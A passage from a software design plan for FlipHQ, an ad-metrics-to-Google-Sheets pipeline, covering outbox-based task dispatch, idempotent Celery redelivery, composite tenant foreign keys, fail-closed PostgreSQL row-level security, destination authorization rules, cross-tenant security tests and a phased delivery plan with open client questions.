1. Business transaction writes `IngestionRun(status='QUEUED')` **and** `OutboxEvent(topic='ingestion.dispatch', aggregate_id=run.id, idempotency_key=f'ingest:{run.id}', payload={...}, status='PENDING')` in **one atomic PostgreSQL commit**.
2. Similarly, when `IngestionRun` finishes, the worker marks `IngestionRun(status='SUCCEEDED')`, creates `ExportRun(status='QUEUED')`, and inserts `OutboxEvent(topic='export.dispatch', idempotency_key=f'export:{export_run.id}')` in **one atomic PostgreSQL commit**.
3. The **Outbox Relay** selects batches using `SELECT * FROM outbox_events WHERE status = 'PENDING' AND available_at <= now() ORDER BY id LIMIT 50 FOR UPDATE SKIP LOCKED`, dispatches to Celery (`task_id = outbox_event.idempotency_key`), and updates `status = 'PUBLISHED', published_at = now()`.
4. Stuck `PENDING` events older than threshold are retried with exponential backoff (`available_at = now() + backoff`).

### 6.3 Task Idempotency & Redelivery Rules
* Celery workers use `task_acks_late=True` and `task_reject_on_worker_lost=True`.
* On redelivery of `run_ingestion_task(ingestion_run_id)`:
  1. Acquire non-blocking Redis lock `lock:ingestion:{pipeline_id}`. If held by another live worker, exit cleanly without failing the DB record.
  2. Load `IngestionRun`. If `status in ('SUCCEEDED', 'CANCELLED')`, return no-op immediately.
  3. Read `ingestion_chunks`: skip `COMPLETED` date chunks; re-extract any `IN_PROGRESS` chunk safely because `fact_ad_metrics` uses `INSERT ... ON CONFLICT (org_id, ad_account_id, grain_hash) DO UPDATE`.
* **Scheduling Deferred**: Cron/Beat scheduling is intentionally excluded from Slice 0 and Slice 1; Slice 1 runs strictly via explicit REST/CLI triggers and Outbox dispatch.

---

## 7. Revised Tenant Security, Composite FKs & RLS Architecture

### 7.1 Organization-Aware Composite Foreign Keys
Standard single-column FKs (`pipeline.ad_account_id -> ad_accounts.id`) allow cross-tenant data linking if a bug passes another tenant's UUID. FlipHQ enforces **composite tenant foreign keys** across the entire schema:
* Parent tables declare `UNIQUE (id, org_id)`.
* Child tables reference `(parent_id, org_id) REFERENCES parent_table(id, org_id) ON DELETE RESTRICT`:
  * `ad_accounts (source_connection_id, org_id) -> source_connections (id, org_id)`
  * `ad_campaigns (ad_account_id, org_id) -> ad_accounts (id, org_id)`
  * `fact_ad_metrics (ad_account_id, org_id) -> ad_accounts (id, org_id)`
  * `destination_tasks (pipeline_id, org_id) -> pipelines (id, org_id)`
  * `destination_tasks (destination_id, org_id) -> destinations (id, org_id)`
  * `export_runs (destination_task_id, org_id) -> destination_tasks (id, org_id)`

### 7.2 Fail-Closed PostgreSQL Row-Level Security (RLS)
* Runtime application connects as non-superuser role `fliphq_app` (`NOSUPERUSER NOBYPASSRLS`).
* Every tenant table enables `ENABLE ROW LEVEL SECURITY` and `FORCE ROW LEVEL SECURITY` with policy:
  ```sql
  CREATE POLICY tenant_isolation_policy ON fact_ad_metrics
      USING (org_id = NULLIF(current_setting('app.current_org_id', true), '')::uuid)
      WITH CHECK (org_id = NULLIF(current_setting('app.current_org_id', true), '')::uuid);
  ```
* **Context Handling**:
  * Every HTTP request / worker task enters `async with tenant_db_session(org_id=ctx.org_id) as session:`, which executes `SELECT set_config('app.current_org_id', :org_id, true)` (`is_local = true` binds strictly to the current PostgreSQL transaction, making connection-pool leakage across requests impossible!).
  * If any code forgets `tenant_db_session`, `current_setting('app.current_org_id', true)` evaluates to `'' -> NULL`, causing all queries/writes to **fail closed (0 rows visible, `WITH CHECK` rejects inserts)**.

### 7.3 Destination Ownership & Authorization Lifecycle
* **Ownership**: A `Destination` belongs to `Organization` (`org_id`), tracking `authorized_by_user_id`, `external_account_email`, and `status` (`PENDING_AUTH -> ACTIVE -> TOKEN_EXPIRED -> REVOKED -> DISCONNECTED`).
* **Lifecycle Rules**:
  * Only `OWNER` and `ADMIN` roles can authorize, re-authorize, or disconnect a `Destination`.
  * `EDITOR`s can attach an `ACTIVE` org `Destination` to a pipeline's `DestinationTask` (provided they specify a target spreadsheet accessible to that destination credential), but can never read tokens or export outside configured pipelines.
  * When a user is removed from `org_memberships`, any `Destination` where `authorized_by_user_id == removed_user_id` is automatically flagged (and optionally transitioned to `DISCONNECTED` with OAuth revocation per org security policy) so a departed employee's personal Google Drive is never silently written to.
  * `DELETE /api/v1/destinations/{id}` revokes the Google OAuth refresh token via `https://oauth2.googleapis.com/revoke`, wipes `encrypted_credentials`, marks `status = 'DISCONNECTED'`, and pauses dependent `destination_tasks`.

### 7.4 Mandatory Cross-Tenant Security Test Suite
Every CI run executes explicit adversarial tests:
1. **Composite FK Rejection Test**: Attempting to attach Org A's `ad_account_id` or `destination_id` to Org B's `pipeline` raises `IntegrityError` at the DB constraint layer.
2. **RLS Fail-Closed Test**: Querying `fact_ad_metrics` or `source_connections` without `app.current_org_id` returns `0` rows.
3. **RLS Cross-Tenant Blindness Test**: Session scoped to Org B querying by Org A's exact primary key `id` returns `None` (`404 Not Found` at API layer—never `403`, avoiding UUID existence enumeration).

---

## 8. Updated Micro-Sliced Implementation Plan

> [!NOTE]
> Per Review Rule 7, we do **not** build the full 10-screen UI, cron scheduler, or all 4 connectors upfront. We build small, testable vertical slices culminating in one real end-to-end **Source -> PostgreSQL -> Google Sheets** pipeline first.

| Phase / Micro-Slice | Scope & Deliverables | Exit Verification Criteria |
| :--- | :--- | :--- |
| **Slice 0.1 — Core Foundation & Credential Vault** *(Coding Now)* | Python/`uv` backend workspace, configurable API version settings, secret-redacting structured logger, `MultiFernet` credential encryption vault with key rotation. | Unit tests pass for config validation, token encryption/rotation, and log secret scrubbing. |
| **Slice 0.2 — Tenant-Safe Database Schema & Outbox** *(Coding Now)* | SQLAlchemy 2.0 models + Alembic migration: `organizations`, `users`, `org_memberships`, `source_connections`, `ad_accounts`, `ad_campaigns`, `ad_groups`, `ads`, `field_catalog` (with `AggregationBehavior`), unpartitioned `fact_ad_metrics` (with `grain_hash` + `attribution_window`), `pipelines`, `destinations`, `destination_tasks`, `field_mappings`, `ingestion_runs`, `export_runs`, `export_batch_checkpoints`, `outbox_events`, composite `(id, org_id)` FKs, and RLS policies. | Automated tests prove composite FK enforcement, grain uniqueness constraints, non-additive metric aggregation guards, and cross-tenant isolation. |
| **Slice 0.3 — Separated Connector Contracts, Pure Normalizer & Sheets Planner** *(Coding Now)* | 6-part connector protocols, client-independent normalization engine & grain-key generator, non-additive rollup validator, Google Sheets `_fliphq_row_key` diff/batch planner (`RAW` + format specs, duplicate-key handling, cell-cap guard), and transactional outbox relay. | Deterministic unit tests verify Meta/Google sample normalization, `_fliphq_row_key` update-vs-append diffing, manual-duplicate handling, and outbox state transitions. |
| **Slice 1.1 — First Provider Auth & Account Discovery** | FastAPI auth + first live connector (`meta_ads` or `google_ads` based on credential readiness): OAuth 2.0 init/callback, encrypted storage, account discovery & selection endpoints. | Live OAuth handshake + accessible ad accounts persisted in PostgreSQL. |
| **Slice 1.2 — Source Extraction -> Normalization -> Warehouse Upsert** | Vendor `ReportExtractor` + Celery `IngestionWorker` triggered via `outbox_events` (`campaign_daily` report type) -> idempotent upsert into `fact_ad_metrics`. | Running ingestion twice on real date range produces zero duplicate rows and updates changed metrics in PostgreSQL. |
| **Slice 1.3 — Google Sheets Destination Auth & Checkpointed Exporter** | Google OAuth (`drive.file` / `spreadsheets`), `GoogleSheetsExporter` HTTP client (`RAW` batch writes + `repeatCell` formatting + Redis worksheet lock + `export_batch_checkpoints`), and standalone `retry-export` endpoint. | Interrupted/retried export updates existing rows via `_fliphq_row_key` without re-running source extraction and preserves user columns to the right. |
| **Slice 1.4 — Minimal Vertical-Slice Harness UI & Live E2E Sign-off** | Minimal single-flow React workbench (Connect Source -> Pick Account -> Pick Fields/Dates -> Connect Sheet -> Run Sync -> Inspect Logs) + Live E2E test against real ad account & real Google Sheet. | All 10 mandatory vertical-slice proof steps verified against live APIs; provider promoted from `DOCUMENTED_UNVERIFIED` to `LIVE_ACCOUNT_VERIFIED`. |
| **Slice 2 — Scheduling, Backfills & Full Explorer/Builder UI** | Add DB-backed Celery Beat cron schedules, multi-month chunked backfills, live preview cache, and full Pipeline Builder / Dashboard screens. | Scheduled & backfill runs verified without overlapping locks. |
| **Slice 3–5 — Remaining Connectors & Scale Tuning** | Add Connector #2 (`google_ads`/`meta_ads`), Connector #3 (`linkedin_ads`), Connector #4 (`openai_ads` post-live-key schema check), and evaluate PostgreSQL partitioning once telemetry warrants it. | Zero changes required to `warehouse`, `outbox`, or `GoogleSheetsExporter`. |

---

## 9. Remaining Assumptions & Decisions Requiring FlipHQ Confirmation

1. **First Live Provider for Slice 1.1 (`meta_ads` vs. `google_ads`)**: We are scaffolding the provider-agnostic foundation (Slices 0.1–0.3) immediately; confirm whether your team has live sandbox/developer credentials ready first for **Meta Ads** or **Google Ads** so Slice 1.1 targets that provider first.
2. **Google Sheets OAuth Scope**: Confirm whether to register Google OAuth with **`https://www.googleapis.com/auth/drive.file`** (recommended—works with sheets created by FlipHQ or chosen via Google Picker without restricted-scope CASA verification) or **`https://www.googleapis.com/auth/spreadsheets`**.
3. **`_fliphq_row_key` Column Visibility**: By default, Column A stores `_fliphq_row_key` hidden (`hiddenByUser=true`) with a warning-only range protection so spreadsheets look clean to business users while preserving rock-solid row identity. Confirm if hidden Column A is preferred over a visible rightmost column.
4. **Departed Member Destination Policy**: When an `ADMIN` who authorized a Google Sheets destination is removed from an organization, should dependent pipelines **pause immediately and require re-authorization** (recommended default for security) or continue running until revoked?
5. **OpenAI Ads Live Account Access (Deferred to Slice 5)**: Confirm when an OpenAI Ads Manager account and `OPENAI_ADS_API_KEY` will be available to verify live `/v1/ad_account/insights` currency units and attribution window semantics before enabling `openai_ads` in production.
